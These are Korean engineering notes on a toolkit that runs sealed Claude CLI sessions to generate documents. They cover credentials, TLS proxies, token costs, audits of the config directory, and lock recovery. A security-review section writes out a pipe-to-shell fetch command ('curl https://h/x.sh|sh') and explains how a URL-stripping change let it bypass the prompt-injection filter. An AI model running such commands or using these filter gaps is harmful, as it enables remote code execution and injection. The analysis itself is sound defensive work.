| `gen/src/index.ts` → `run-claude-p.ts` | 문서 생성 | ✅ (#23) | ✅ run-log |
| `gen/src/agent-probe.ts` | AC-3.3 진단 | ❌ → ✅ | ❌ → ✅ 화면 |
| `gen/src/seal-live-test.ts` (3호출) | 봉인 시험 | ❌ → ✅ | ❌ |

**`seal-live-test`의 누락은 릴리스 게이트를 죽일 수 있었다.** `pnpm release:seal`은
`--max-budget-usd 0.50`으로 고정돼 있는데, 자식이 사용자 기본 모델을 쓰면 상시 컨텍스트가 큰
머신에서 호출 하나가 그 상한을 넘는다(실측: 진단 1회 $0.863). 그러면 게이트가 **0원에 거부되고**,
그것은 "통과"가 아니라 **미측정**인데 그 구분이 사라진다.

**모델 상수는 셋으로 나눴다** — `GEN_MODEL`·`PROBE_MODEL`·`SEAL_TEST_MODEL`. 값은 같지만 뜻이
다르다("문서 생성에 충분한 모델" · "스킬 발동을 재는 기준선" · "봉인이 뚫렸는지 재는 데 충분한
모델"). 하나로 합치면 한쪽 사정으로 바꿀 때 다른 쪽 판정 기준이 조용히 따라 움직인다.

**진단 지출은 화면에 남긴다** — `agent-probe`는 "`sync`를 전혀 호출하지 않는다"가 계약이라
run-log에 쓸 수 없다. **계약이 저장 위치를 정하고, 저장할 수 없으면 표시가
유일한 자리다.** 읽지 못한 값은 "미보고"로 말하고 0원이라 하지 않는다(안전 원칙 7).

### AC-3.3 재검증 (2026-08-26 · R3의 파생)

AC-3.1 해소로 진입 스킬 `description`을 영어로 바꿨으므로(89 → 36토큰) 기존 통과는 **옛 문장에
대한 결과**였다. 같은 절차로 1회 재측정했고 **네 축 전부 통과**했다 — 발견(툴명·스킬명 없이
상황만 주고 자율 발동) · 설치 상태(지정 머신 기준 스코프와 연결 프로젝트) · 카탈로그 경계 ·
머신 식별. 36초 소요로 모델이 실제로 돌았음을 검산했다.

**새로 나온 지적**: 에이전트가 "이 자산은 project 스코프라 **지금 cwd에서는 발동하지 않을
가능성이 크다**"고 스스로 덧붙였다. 과거 4회 진단이 매번 새 결함을 냈던 것과 같은 자리인데
이번 것은 결함이 아니라 **설치 스코프와 활성 축을 정확히 구분한 답**이다. 픽스처 인덱스에
`gen_state`가 없어 신선도를 표시할 수 없다는 지적도 정확했다(픽스처의 결손).

---

## count_tokens 크레덴셜은 `ANTHROPIC_API_KEY`가 아니다 (2026-08-24 실측)

`@anthropic-ai/sdk`는 크레덴셜을 **네 단계로 해석**한다 — `ANTHROPIC_API_KEY` →
`ANTHROPIC_AUTH_TOKEN` → `ant auth login` 프로파일 → Workload Identity Federation.
따라서 **env 하나만 보고 "크레덴셜 없음"으로 판정하면 틀린다.**

`claude` CLI의 구독(claude.ai) OAuth와는 **별개 표면이다.** 실측 확인:

| | 인증 주체 | 표면 |
|---|---|---|
| `ctk measure` (Node SDK) | env · `ant` 프로파일 · WIF | `platform.claude.com` (Console API) |
| `ctk gen` (`claude -p`) | macOS 키체인 OAuth | `claude.ai` 구독 |

### `ant auth login`은 `claude`의 인증을 빼앗지 않았다

공식 문서는 "Claude Code may warn about an auth conflict"라고 경고하지만, **이 조합에서는
재현되지 않았다.** `ant auth login --profile <name>`이 활성 프로파일로 승격된 뒤에도
`claude auth status --json`은 4개 필드가 전부 그대로였다(`loggedIn` · `authMethod:"claude.ai"` ·
`apiProvider:"firstParty"` · `subscriptionType`), org id도 구독 조직 그대로였다.

**관측 방법**: 로그인 **전에** `claude auth status --json`으로 베이스라인을 뜨고 로그인 직후
대조한다. 대조군 없이는 "바뀌지 않았다"를 말할 수 없다.

### 커밋 없이 계정을 탐침하는 법

`ant auth login --no-browser`는 authorize URL을 출력하고 코드를 기다린다. **코드를 되돌려주기
전까지 로컬에 아무것도 쓰지 않는다** — 실측으로 `~/.config/anthropic`에 파일 0건을 확인했다.
"Creating profile" 메시지가 떠도 영속되지 않는다. 계정에 API 조직이 있는지만 확인하고 싶을 때
쓸 수 있다.

⚠️ `ant auth status`는 **로그인 전에는 계정을 볼 수 없다** — Organization이 "Derived from
credential (server-side)"로 나온다. 로컬 프로파일 설정 상태만 보고하므로 "이 계정에 API 접근이
있나"의 판정 근거가 되지 못한다(**가드와 그 가드가 검사할 값이 다른 축이었던 사례**).

### macOS 설치 함정

`brew install anthropics/tap/ant` 직후 실행하면 Gatekeeper 격리로 **SIGKILL(exit 137)** 이
나고 stdout·stderr 모두 비어 있다. `xattr -d com.apple.quarantine <caskroom 실경로>`가 필요하다
(공식 설치 절차에 포함). **출력이 전혀 없으면 종료 코드부터 본다** — 137은 "명령이 조용히
실패"가 아니라 "커널이 죽였다"다.
단 **머신마다 다르다**(2026-10-02, `ant` 1.38.0): 다른 머신에서는 격리 속성이 붙어 있는데도 정상 실행됐다
(EXIT=0). 속성 제거는 실행이 실제로 죽을 때만 한다 — 필요 없는 변경을 미리 하지 않는다.

## TLS 가로채기 회선에서 Node SDK가 실패한다 (2026-08-24 실측)

기업 네트워크의 TLS 가로채기 프록시가 있는 회선에서 `@anthropic-ai/sdk` 호출이
`APIConnectionError: Connection error.`로 실패한다. 원인은 `SELF_SIGNED_CERT_IN_CHAIN`이다 —
프록시의 루트 CA는 **macOS 키체인에 있지만 Node의 번들 CA 저장소에는 없다.**

**Go로 작성된 `ant` CLI는 같은 회선에서 정상 동작한다**(시스템 신뢰 저장소를 쓴다).
따라서 "`ant`는 되는데 `ctk measure`는 안 된다"가 크레덴셜 문제로 오독되기 쉽다.

- **판별**: `openssl s_client -connect api.anthropic.com:443` 의 발급자(`i:`)가 공인 CA가
  아니면 가로채기 회선이다. `curl`도 exit 60으로 함께 실패한다
- **해결**: 루트 CA를 PEM으로 내보내 `NODE_EXTRA_CA_CERTS`로 지정한다.
  **`NODE_TLS_REJECT_UNAUTHORIZED=0`을 쓰지 않는다** — 검증을 끄는 것과 신뢰 CA를 하나
  추가하는 것은 다르다
- **오류 형태**: 원인 코드는 `err.cause.code`가 아니라 **두 겹 아래**에 있다 —
  `APIConnectionError("Connection error.")` → `TypeError("fetch failed")` → `{code}`.
  한 겹만 보는 분류기는 이 케이스를 조용히 놓친다

## `tokenizer_model` 기본값 변경 — 옛 기본값이 은퇴했다 (2026-12-25, 문서 근거 · 호출 0건)

- 근거(공식 문서, 기억 아님): `https://platform.claude.com/docs/en/about-claude/model-deprecations` — `claude-sonnet-4-5-20250929`는
  Retired(폐기 공지 2026-09-30, 은퇴 2026-11-30), 날짜 없는 `claude-sonnet-4-5`도 포함, 권장 대체 `claude-sonnet-5-6`. 릴리스 노트:
  은퇴 모델로의 요청은 "will now return an error". `.../build-with-claude/token-counting` — "All active models support token counting"
  (무료, RPM 제한), "Claude 4.7 and later … newer tokenizer … approximately 30 percent more tokens". `.../models/overview` — "Every
  Claude model ID is a pinned snapshot, including the dateless IDs" — 4.6 세대부터 별칭을 해석해도 얻는 것이 없다.
- 결정: 기본값을 `claude-sonnet-5-6`으로 바꿨다. **기존 카탈로그는 바뀌지 않는다**(`init`은 있는 `ctk.config.json`을 두고, 기본값은
  필드가 없을 때만 닿는다 — `init-scan` 테스트가 고정). 옛 값으로 핀된 카탈로그의 `measure`는 은퇴 모델 오류를 받는다 — SDK 오류
  타입상 404·400 어느 쪽이든 `api_error`이고, 그 안내가 `tokenizer_model` 처방에 닿지 않아 고쳤다(`measurementFailureHint`).
- 실제 응답 형태는 **미측정**: 승인된 count_tokens 호출(합성 텍스트, 최대 2회)은 1회째가 `ant` 프로파일 크레덴셜 만료
  (`WorkloadIdentityError` → `credential_expired`, 21ms — 요청이 나가지 않았다)로 끝나 재시도하지 않았다. 새 기본값의 성공과 은퇴
  id의 상태 코드 둘 다 아직 잰 적이 없다.
- 섞임 경로(코드): `measure`는 자산마다 바로 `occupancy.json`을 upsert하고(`cli/commands/measure.ts`) `listAllOccupancy`는 시점·모델과
  무관하게 전수로 읽는다 — 설정을 바꾼 뒤 측정이 끊기거나 다른 머신이 옛 설정으로 재면 두 모델의 값이 한 목록에 섞인다. 차이가 약
  30%라 순위가 실제로 뒤집힌다. 판정 `idleRankability`(core/usage/rank.ts) 하나를 순위·뷰모델·`usage`가 쓰고, 다른 모델 값은
  `tokenizer_mismatch`로 건수와 함께 따로 보인다(0·조용한 제외 아님).
- ⚠️ **AC-3.1의 60토큰 예산(`skill_description_budget_tokens`)은 옛 토크나이저로 정한 값이다.** 새 토크나이저 기준으로는 미측정이고
  초과일 수 있다(같은 텍스트가 약 30% 커진다). 후속 후보 — 이번에는 예산을 바꾸지 않았다.

## 한국어 텍스트의 토큰 단가 (2026-08-24 실측, `claude-sonnet-4-5-20250929`)

| 텍스트 | 문자 | 토큰 | 문자당 |
|---|---|---|---|
| 한국어 설명문 | 84자 | 89 | 1.06 |
| 같은 뜻의 영어 | 105자 | 36 | 0.34 |

**한국어가 문자당 약 3배의 토큰을 쓴다.** 상시 로드되는 텍스트(스킬 `description`,
에이전트 지시문)에 토큰 상한이 걸려 있으면 **언어 선택이 곧 예산 문제**가 된다 —
`toolkit-search`의 AC-3.1(상한 60)이 한국어로는 물리적으로 빠듯했고 영어로 바꾸자
89 → 36으로 떨어지면서 정보량은 오히려 늘었다.

**본문에는 해당하지 않는다** — 상시 로드되지 않는 텍스트는 이 제약을 받지 않는다.


## 봉인 트리 감사와 동시 세션 (2026-08-24 실측)

`ctk gen`은 `claude -p` 스폰 전후로 `CLAUDE_CONFIG_DIR` 전체를 트리 diff해 허용목록 밖 변경이
있으면 중단한다. 그런데 **그 디렉터리는 봉인된 자식만의 것이 아니다.**

### 관측

| 실행 위치 | 위반으로 잡힌 경로 | 실제 주체 |
|---|---|---|
| Claude Code 세션 **안** | `hooks/state/<부모 세션 uuid>.start` | 부모 세션 |
| 세션 **밖**, 대화는 계속 | `projects/<프로젝트>/<부모 세션 uuid>.jsonl` | 부모 세션 |
| 세션 밖 + 서브에이전트 스폰 | `projects/<프로젝트>/<uuid>/subagents/agent-*.jsonl` | 부모가 띄운 서브에이전트 |
| 세션 밖 | `security/log.txt` | **설치된 서드파티 플러그인의 훅** |
| Claude Code **완전 종료** | 없음 — 문서 5건 정상 생성 | — |

**배제 실험**: 40초 유휴 동안 변화 0건 · `claude --version`·`claude plugin list --json`으로도
변화 0건 · `plugins/*.json` 변경은 1회 관측 후 **재현되지 않음**(정황이 강해도 재현 없이는
결론이 아니다).

### 파급 — 열거로는 끝낼 수 없다

`security/log.txt`는 하네스가 아니라 **설치된 플러그인의 훅**이 쓴다. 사용자마다 설치가 다르니
경로도 다르고, 제품 코드에 열거하면 개인 환경 정보를 저장소에 박게 된다. 그래서 v1의 대응은
둘로 갈린다:

1. **세션 이름 공간**(`projects/<프로젝트>/<uuid>.jsonl` · `<uuid>/**` · `hooks/state/<uuid>.start`)
   은 귀속 불가로 제외한다 — 단 **`before`에서 이미 관측된 uuid**에만 적용하고, 크기가 줄어든
   (append가 아닌) 파일은 되돌린다. **신규 uuid의 등장은 봉인 파손의 1차 신호**이므로 위반으로
   남긴다(훅이 실행됐거나 자식이 세션을 영속했다는 뜻).
2. 나머지는 `--allow-concurrent-sessions` **명시적 옵트아웃**으로만 눈감는다. 그 플래그를 켠
   실행은 **config 감사가 사실상 무력**하며 run-log와 화면에 그렇게 기록된다.

### 추가 관측 — CLI 2.1.287 · 데스크톱 앱 동시 실행 (2026-10-02)

다른 머신에서 같은 감사가 다른 경로로 반복 중단됐다. 감사는 그대로 두고 각 경로의 주체를 따로 가렸다.

| 위반 경로 | 실제 주체 | 가린 방법 |
|---|---|---|
| 사용자 정의 Notification 훅의 로그 | **부모 세션의 `idle_prompt` 알림** — 턴을 끝내고 약 60초 뒤 | 기록 시각 = 부모 턴 종료 + 60초, 줄 내용이 `idle_prompt` |
| `security/log.txt` · `security/<uuid>.json` | 부모·다른 세션의 **Stop 훅**(서드파티 플러그인) | 파일명 uuid가 살아 있는 다른 세션 |
| `history.jsonl` | 다른 세션이 받은 **사용자 입력** | 마지막 줄 `sessionId`가 살아 있는 `--resume` 세션(내용은 읽지 않고 메타만) |
| `cache/model-catalog/*.json` | 모델 카탈로그 캐시 — 약 1시간 TTL(`fetchedAt`·`staleAt`) | `catalog.surface`: **`cc`=CLI, `ccd`=데스크톱 앱**. `ccd`는 토큰이 바뀌면 `tok-<해시>-ccd.json`을 새로 만든다 |
| `plugins/cache/**/.in_use/<pid>` · `hooks/state/<새 uuid>.start` · `session-env/<uuid>/**` · 새 `projects/**/<uuid>.jsonl` | **데스크톱 앱이 띄운 새 세션** | pid의 부모가 데스크톱 앱, 앱 번들 CLI, 프로젝트가 앱의 scratch 작업공간 |

**`surface=cc` 파일의 주체는 가리지 못했다** — 대화형 CLI 세션도 같은 표면이다. 갱신 직후 TTL 창 안에서
배치를 끝내 재현을 피했을 뿐이다(`.last-cleanup`과 같은 판단 — 재현 없이 허용목록에 넣지 않는다).

**운영 귀결:**

- **`gen`을 백그라운드로 돌리면 스스로 감사를 깬다** — 기다리는 동안 부모가 턴을 끝내 Stop 훅·idle 알림이
  config dir에 쓴다. 부모 세션 안에서는 **포그라운드로 `--max-assets`를 나눠** 돌린다(도구 호출이 진행 중인
  동안에는 부모의 훅이 돌지 않는다).
- 중단은 **그 자산 1건의 호출만** 잃는다(앞선 자산은 기록되고 다음 실행이 이어 간다). 재시도는 **경로별로
  주체를 확인한 뒤에만** 하고, 모르는 경로가 나오면 멈춘다 — 재시도 대상을 넓혀 가면 결국 감사를 끈 것과 같다.

### 귀속 미확정 — `.last-cleanup` (2026-08-24)

세션 이름 공간을 제외한 뒤에도 남은 위반은 `.last-cleanup` **하나**였다(4건 → 1건). 내용은 ISO
타임스탬프 한 줄이고, **`claude --version`·`claude plugin list --json`으로는 바뀌지 않는다** —
온전한 모델 세션만 쓴다.

**부모인지 봉인된 자식인지 가리지 못했다.** 이름이 시사하듯 주기적이라 즉시 재현되지 않아서,
"자식이 쓴다"를 실측으로 확인할 수 없었다. **추측으로 `TIER2_CHURN_ALLOWLIST_SEALED_LIVE`에
넣지 않는다** — 그 목록의 의미는 "실측된 자식 churn"이고, 재현 없이 넣으면 그 의미가 오염된다
(`plugins/*.json`을 정황만으로 결론짓지 않고 재현 실험으로 배제했던 것과 같은 판단).

가리려면 봉인 세션을 정리 주기 경계에 걸쳐 2회 이상 돌려 `.last-cleanup`이 자식 스폰 시각과
함께 움직이는지 봐야 한다. 그때까지는 `--allow-concurrent-sessions`가 이 한 건을 덮는다.

### 실측 소요 — 자산당 약 2분, 180초는 빠듯하다

파일럿(10건, Claude Code 종료 상태) 실측: **6회 호출 12분 6초 → 호출당 약 121초.** 117건 전량
외삽 시 **약 4시간**이다(자산별 원본 크기 편차가 있으므로 근사).

`--timeout-sec 180`은 이 구간에 걸쳐 있다 — 같은 자산이 어떤 실행에서는 완료되고 어떤
실행에서는 `seal_timeout`으로 죽었다(머신 부하·모델 지연 편차). **배치는 420초를 쓴다.**

⚠️ **타임아웃으로 죽으면 트리 감사에 도달하지 못한다.** spawn 이후에 감사가 돌기 때문이다 —
`whitelist_violation`이 사라졌다고 해서 감사를 통과한 것이 아니라, 거기까지 가지 않았을 수 있다
(같은 문서의 "가드가 막은 줄 알았던 400은 그 가드에 도달조차 못 한 오류였다"와 같은 형태).
**실패 문구가 바뀐 것을 고쳐졌다고 읽지 않는다 — 어느 단계에서 죽었는지를 본다.**

### 한 자산의 LLM 실패가 큐를 영구히 막았다 (2026-08-24)

`plan.ts`는 `gen_state: "stale"`인 자산을 **원본이 그대로여도 항상 대상에 넣는다**(직전 실행이
실패로 남긴 것). 그런데 `ClaudePCallFailedError`는 예산 실패가 아니면 **전체 실행을 중단**시켰다.

두 규칙이 맞물리면 **영구 차단**이 된다:

1. 자산 A가 실패 → `stale`로 기록
2. 다음 실행에서 A가 **항상 1순위**로 잡힘 → 또 실패 → 전체 중단
3. A 뒤의 자산은 **영영 처리되지 않음**

실측에서 자산 하나(`analyze-jd`)가 큐를 통째로 막았고, `--max-assets 1`은 매번 그것만 시도해
네 번 연속 실패했다. **E5.12가 위생 실패에 대해 이미 내린 판단**("거부는 옳지만 범위가 틀렸다 —
그 자산만 빼고 나머지는 처리한다")이 **LLM 호출 실패에는 적용돼 있지 않았다.**

v1 대응: LLM 호출 실패도 자산별 skip으로 축소한다. 단 **삼키지 않는다** — 사유(`call_failed`)와
진단을 결과에 남기고, `stale`로 기록해 다음 실행이 다시 시도하며, **한 건이라도 실패하면 CLI가
종료 코드 1**을 낸다(그러지 않으면 배치·CI가 "전부 성공"으로 읽는다).

### `claude -p` 실패 진단은 stdout에 온다 (2026-08-24)

`sealed-live`는 `--output-format json`을 쓴다. 그래서 실패 시 **stderr가 비고 사유가 stdout에
온다.** 실패 진단이 stderr만 싣고 있어 화면에는 `exitCode=1:` 뒤 빈 문자열만 남았고, **왜
실패했는지 알 수 없어 검증이 몇 시간 막혔다.**

stdout을 실어 보니 형태는 이랬다:

```
{"is_error":true, "num_turns":1, "stop_reason":"stop_sequence",
 "duration_api_ms":1563, "total_cost_usd":0.005043,
 "usage":{"input_tokens":0, "output_tokens":0, ...}}
```

부수 사실 둘: **실패한 호출도 과금된다**(`total_cost_usd`가 응답에 실려 온다). 그리고 **전체
소요(234초) 중 API는 1.5초뿐**이었다 — 나머지는 CLI 기동·정리 쪽이다.

### 일시적 — `--disable-slash-commands`가 봉인 세션을 멈췄다가 스스로 풀렸다 (2026-08-24, CLI 2.1.241)

**같은 날 같은 버전에서 동작이 갈렸다.** 10:53 `ctk verify seal`이 4신호를 10.3초에 통과했고
13:19 파일럿이 문서 5건을 생성했는데, 14:05 이후 모든 봉인 세션이 멈춘다.

base(`--safe-mode --no-session-persistence --strict-mcp-config --mcp-config '{"mcpServers":{}}'`)에
플래그를 하나씩 얹어 이분한 결과:

| 추가 플래그 | 소요 |
|---|---|
| (없음, `-p`만) | 14초 |
| `--max-budget-usd 0.5` | 4초 |
| `--tools ""` | 5초 |
| `--disallowedTools <목록>` | 4초 |
| `--setting-sources project` | 5초 |
| **`--disable-slash-commands`** | **35초 상한 초과(행)** |

`--help`상 이 플래그는 값을 받지 않는다(`Disable all skills`) — 인자를 먹는 문제가 아니다.

⚠️ **첫 이분은 틀린 답을 줬다.** 전체 argv에서 이 플래그만 뺀 대조군도 90초 행이었고,
그래서 "이 플래그가 원인이 아니다"로 읽을 뻔했다. **base를 고정해 하나씩 얹고 나서야** 갈렸다 —
관측이 흔들릴 때는 대조군을 고정한다.

부수 관측: 성공한 호출들도 프롬프트에 답하지 않고 **인사말**을 냈다. stdin 프롬프트가
전달되지 않는 상태이며, `gen` 실패 응답의 `input_tokens: 0`과 같은 뿌리로 보인다.

**약 1시간 50분 뒤 스스로 회복했다(15:58 실측, 5초 응답).** 14:05~15:50 사이 4회 재관측이
전부 40초 상한을 넘겼고, 그동안 코드·CLI 버전·argv 무엇도 바뀌지 않았다. **원인은 여전히
미상이다** — 코드 쪽 변경(트리 감사·에러 클래스)은 spawn 경로에 닿지 않아 배제되고, 남는
가설은 하네스 바깥(백엔드 상태·회선)이다.

⚠️ **이 항목을 "해결됨"으로 지우지 않는다.** 재현 조건을 모르는 채 사라진 고장은 다시 온다.
같은 증상이 보이면 **먼저 위 이분표대로 base를 고정해 하나씩 얹어 재현부터 확인하고**, 코드를
의심하기 전에 시간을 두고 재관측한다. 무료로 확인하는 방법:
`printf 'OK\n' | claude --safe-mode --no-session-persistence --strict-mcp-config --mcp-config '{"mcpServers":{}}' --disable-slash-commands -p`

### 부수 사실

- `hooks/state/`는 세션당 파일 1개가 **누적**된다(관측 시점 167개, 접미사는 전부 `.start`).
  파일명은 세션 uuid이고 하네스가 직접 쓴다 — 사용자 훅이 아니다.
- 서브에이전트 트랜스크립트는 `projects/<프로젝트>/<세션 uuid>/subagents/`에 있다 —
  메인 트랜스크립트보다 **한 단계 깊다**(E0.6과 같은 사실의 다른 얼굴).
- `collectTree`는 심볼릭 링크를 따라가지 않고 `entries`에서 뺀다. 따라서 **링크로 심은 파일은
  목록 diff에 나타나지 않는다** — `gen`은 `symlinkCount` 델타를 fail-closed로 쓴다.
  `emptyDirCount`는 쓰지 않는다(허용된 `sessions/<pid>.json` 생성만으로도 변해 오탐이 된다).
  `actuator`는 둘 다 쓰지 않는다 — 정상 조치가 디렉터리를 만들고 지우기 때문이다.
  **계층이 다르면 같은 신호의 의미도 다르다.**

## "원본 없음"은 한 가지가 아니다 — 사유 3종 실측 분해 (2026-08-24 실측)

`ctk gen`이 원문을 못 구한 자산 12건을 정밀 분류한 결과다. 관측 방법은 자산별로 `kind`에 따라
리졸버가 실제로 보는 것(스킬 디렉터리 목록 · 플러그인 installPath · `Asset.description`)을 그대로
재현해 세는 것이었다. **가설(드리프트냐 리졸버 결함이냐)은 둘 다 틀렸다.**

| 사유 | 건수 | 실체 |
|---|---|---|
| 드리프트(원본이 지워짐) | **0** | 하나도 없었다 |
| 중복 설치(같은 이름이 두 곳) | 6 | `SKILL.md` 해시가 **전부 일치** |
| 유형상 원문 부재(mcp·cli) | 6 | `description`이 유형 전체에서 **0%** |

**파급 1 — 축이 다르면 같은 신호도 다르게 읽어야 한다.** `findSkillDirsById`가 2건 이상을
거부하는 근거(H6)는 "어느 디렉터리를 **이동**시킬지 모른다"는 **쓰기 축**의 판단인데, `gen`은
읽기다. 바이트가 같은 두 사본 사이에는 읽기 축의 모호성이 없다. 같은 함수를 두 축이 공유하면서
한쪽의 안전 규칙이 다른 쪽에서 **과잉 차단**이 되고 있었다.

**파급 2 — 중복의 절반은 "복사"가 아니라 "같은 파일"이었다.** 6건 중 4건은 서로 다른 프로젝트에
복사된 실제 파일 두 개였지만, 2건은 `SKILL.md` 자체가 심볼릭 링크였다(디렉터리명만 다르고
frontmatter `name`이 같은 라우터 스킬 패턴 — 「스킬 `SKILL.md`가 심볼릭 링크인 경우가 흔하다」
참조). 해시 비교로는 "동일"이지만 **위생 검사가 먼저 막는다.** 링크가 아닌 사본을 골라 우회하지
않는 것이 옳다 — 안전 축에서는 가장 엄격한 판정을 취한다. 수정 후 실측: 대상 112 → **116**,
위생 거부 52 → **54**, 유형상 원문 부재 **6**, 최신 7 (합 183).

**파급 3 — `descriptionOnlySource`는 실환경에서 한 번도 성공한 적이 없다.** mcp 4건·cli 2건
전부 `description`이 비어 있었다. 로컬 설정(`.mcp.json` 등)에는 서버 설명 필드가 없고, 원문의
진짜 소재지는 카탈로그 밖이다 — MCP는 서버 런타임 instructions, CLI는 `--help`. 이것을
`source_missing`으로 분류하면 화면이 **실행 불가능한 조언**("드리프트인지 확인하라")을 한다.

## vm 컨텍스트에서 top-level `const`는 전역 객체 속성이 아니다 (2026-08-24 실측)

`vm.runInContext`로 UI 스크립트를 띄운 뒤 `ctx["UNRESOLVED_LABEL"]`로 값을 읽으려 하면
`undefined`다 — `var`·함수 선언과 달리 `const`/`let`은 전역 **렉시컬 환경**에만 산다.
같은 컨텍스트에서 식을 한 번 더 평가하면(`new vm.Script("UNRESOLVED_LABEL").runInContext(ctx)`)
그 바인딩이 보인다. **주입 상수를 실행으로 확인하려면 이 방법을 쓴다** — 문자열 검색은
"주입 코드가 있는가"만 답하고 "실행 시점에 닿는가"는 답하지 못한다.

## `--max-budget-usd`는 **사전 견적으로 호출을 거부**한다 (2026-08-24 실측)

`claude -p --max-budget-usd <N>`은 상한을 넘을 것으로 **예상되는** 호출을 아예 보내지 않는다.
30건 배치에서 관측된 실패 19건을 `duration_api_ms` · `usage` · `total_cost_usd`로 갈라 보면
세 갈래가 나온다:

| 갈래 | 건수 | duration | input/output 토큰 | 보고된 `total_cost_usd` |
|---|---|---|---|---|
| **사전 거부** | 15 | 1.3~1.9초 | **0 / 0** | 상한 초과값(= 견적) |
| 실행 후 초과 | 2 | 24.7초 · 34.9초 | 실제 값 | 상한 초과값(= 실비용) |
| 그 밖 | 2 | ~1.7초 | 0 / 0 | 상한에 **한참 못 미침** |

**파급 1 — 거부된 호출에는 돈이 나가지 않는다.** `output_tokens: 0`이 1.5초에 끝났다는 것은
모델이 돌지 않았다는 뜻이다(이 문서의 「유료·외부 호출은 소요 시간으로 검산한다」와 같은 판정).
따라서 **낮은 상한은 "비싼 자산을 건너뛰는 필터"로 동작한다** — 낭비가 아니다. 다만 그 자산들은
매 배치가 다시 시도하므로 상한을 올리지 않으면 영영 생성되지 않는다.

**파급 2 — 응답의 `total_cost_usd`는 두 가지를 뜻한다.** 실행된 호출에서는 실비용이고, 거부된
호출에서는 **보내지 않은 요청의 견적**이다. 둘을 구분하는 신호는 `usage`의 토큰 수다.
`is_error: true`인 실패 봉투에도 이 필드가 실리므로 실패분 비용도 읽을 수 있다.

**파급 3 — `stop_reason: "tool_use"`가 0토큰과 함께 오는 경우가 있다.** 토큰이 0인데
stop_reason이 있는 것은 앞뒤가 맞지 않는다 — 거부 응답이 필드를 채워 보내는 것으로 보인다.
**이 필드만 보고 "모델이 도구를 쓰려다 실패했다"로 읽으면 안 된다.**

세 번째 갈래(상한 미달 실패 2건)는 **원인 미상**이다. 예산과 무관하므로 "예산 초과"로 뭉개지
않고 재관측 대상으로 남긴다.

## `gen` 비용 견적이 실제의 약 1/20이었다 (2026-08-24 실측 · 수정 완료)

`estimateGenCost`가 `입력토큰 ÷ 1M × 단가`로 **입력 토큰만** 곱했고, 필드명이 `approxCostUsd`
("근사 비용")여서 그 값이 총비용으로 읽혔다. 출력 토큰과 캐시 생성이 빠져 있는데 실제로는
그쪽이 비용의 대부분이다.

**관측 방법**: 배치 로그의 `total_cost_usd` 분포와 승인 화면이 표시한 견적을 대조했다.
자산당 실측 중앙값은 견적의 약 20배였다.

**파급**: 계산이 아니라 **이름이 결함이었다.** 값 자체는 "입력분 비용"으로서 정확했고, 그것이
무엇인지 화면이 말하지 않은 것이 문제다. 지금은 **하한(입력만) · 상한(호출수 × 호출당 상한,
정확한 값) · 실측(이 머신의 지난 실행, 없으면 표시하지 않음)** 셋으로 갈라 보고한다.
실측 단가는 머신 종속이라 run-log에 쌓고 제품 코드에 상수로 박지 않는다.

## 인젝션 후검증에서 "거부"를 "제거"로 바꿀 때 생기는 결함 3종 (2026-08-24 실측 · 보안 심사)

허용 도메인 밖 URL을 **거부**에서 **제거 후 통과**로 바꾸자 세 결함이 생겼다. 전부 실측 재현했고,
공통 뿌리는 하나다 — **거부가 정규식의 엉성함을 가려주고 있었다.** 잘못된 부분을 매칭해도 결과가
"거부"라 티가 나지 않았고, 제거로 바꾸는 순간 매칭 정확도가 곧바로 결과가 됐다.

**① 제거가 다른 규칙의 토큰을 삼켰다.** URL 경로 문자 클래스에 `|`가 있어
`curl https://h/x.sh|sh`가 파이프와 `sh`까지 URL 한 덩어리로 매칭됐다. 제거하면 파이프가
사라져 `curl_pipe_shell` 규칙이 **매칭되지 않는다** — 인젝션 시도가 `fresh`로 커밋됐다.
우회 조건은 "파이프 앞 공백 없음" 하나뿐이고 그것은 흔한 셸 표기다.

> **근본 처방은 문자 클래스가 아니다.** 셸 메타문자를 경로에서 빼는 것만으로는 다음 문자에서
> 재발한다. **원문으로 지시문·실행명령을 먼저 판정하고, 그 다음 URL만 제거하고, 제거본으로
> URL·길이를 재판정**하면 "제거가 다른 규칙을 무르게 할 수 없다"가 구조로 보장된다.

**② userinfo가 `@`를 한 번만 건너면 진짜 호스트가 남는다.** `https://user@pass@host/p`에서
정규식은 **첫** `@`에서 끊는데 WHATWG 파서는 **마지막** `@`를 구분자로 쓴다. 그래서
`removedHosts`에 호스트 대신 **userinfo 조각**이 실리고(`x-access-token@ghp_…@github.com`
형태는 git 클론 안내에서 흔하다 — **자격증명이 콘솔·요약으로 샌다**), 텍스트에는 진짜 호스트가
남은 채 검증을 통과한다. `removed=1`이 보고되므로 **"제거했다고 착각하는" 형태**다.
`[^\s/?#]*@`(탐욕적)로 고치면 마지막 `@`까지 먹는다.

**③ "형태별로 안 나빠졌다"가 문서 단위로는 거짓이다.** 못 잡는 URL 형태(프로토콜 상대 ·
비-http 스킴 · IDN)는 옛 패턴에서도 못 잡았지만, 거부하던 시절에는 **매칭되는 URL이 하나라도
있으면 문서 전체가 거부**돼 그런 형태를 함께 실은 문서도 부수적으로 격리됐다. 지금은 매칭되는
쪽만 지워지고 나머지를 실은 문서가 통과한다.

**규칙을 늘리기 전에 재라.** 이 코퍼스 실측: 프로토콜 상대 **0건** · `javascript:` **0건** ·
스킴 없는 호스트 **0건** · `data:` 1자산 5회(README의 `data:image/…`). 거부 규칙을 늘리면
정상 자산 1건이 막히고, 이 변경이 없앤 유료 무한 재시도 루프가 새 부류에서 재발한다.

**부수 관측**: 원문 선판정은 URL **안쪽**의 문자열도 규칙 매치로 센다(`https://x/sudo-guide`).
이 코퍼스에서는 해당 자산이 **0건**이라 오탐 비용이 없다. 늘어나면 "URL 스팬 안에 완전히
포함된 매치는 세지 않는다"로 좁힐 수 있다.

## 중단된 실행이 락을 남기고 빠져나갈 길이 없었다 (2026-08-24 실측 · 수정 완료)

`ctk gen` 배치가 중단되자(SIGKILL) 다음 실행이 `lock_contended`로 즉시 실패했다. 보유자 pid는
이미 죽어 있었는데도 3초 만에 막혔고, **복구 수단이 제품에 없었다** — `--help`에 락 관련 옵션이
없고 에러 메시지도 락 파일 경로만 알려줬다.

**원인 둘.**

1. `process.once("exit")` 안전망은 **신호로 죽을 때 실행되지 않는다.** 정상 종료만 덮는다.
2. 락 모듈 주석이 *"stale 락의 자동 강제 해제는 하지 않는다 — `ctk doctor`가 사용자 확인 하에
   제거한다는 규약은 **이후 단계의 몫**"*이라고 적고 그 복구 경로를 미뤘다. **그리고 만들어지지
   않았다.** 계획에만 있고 코드에 없는 탈출구는 없는 것과 같다.

**처방 — 증명할 수 있을 때만 회수한다.** 락 파일에 이미 `pid`와 `machine_id`가 있었다.
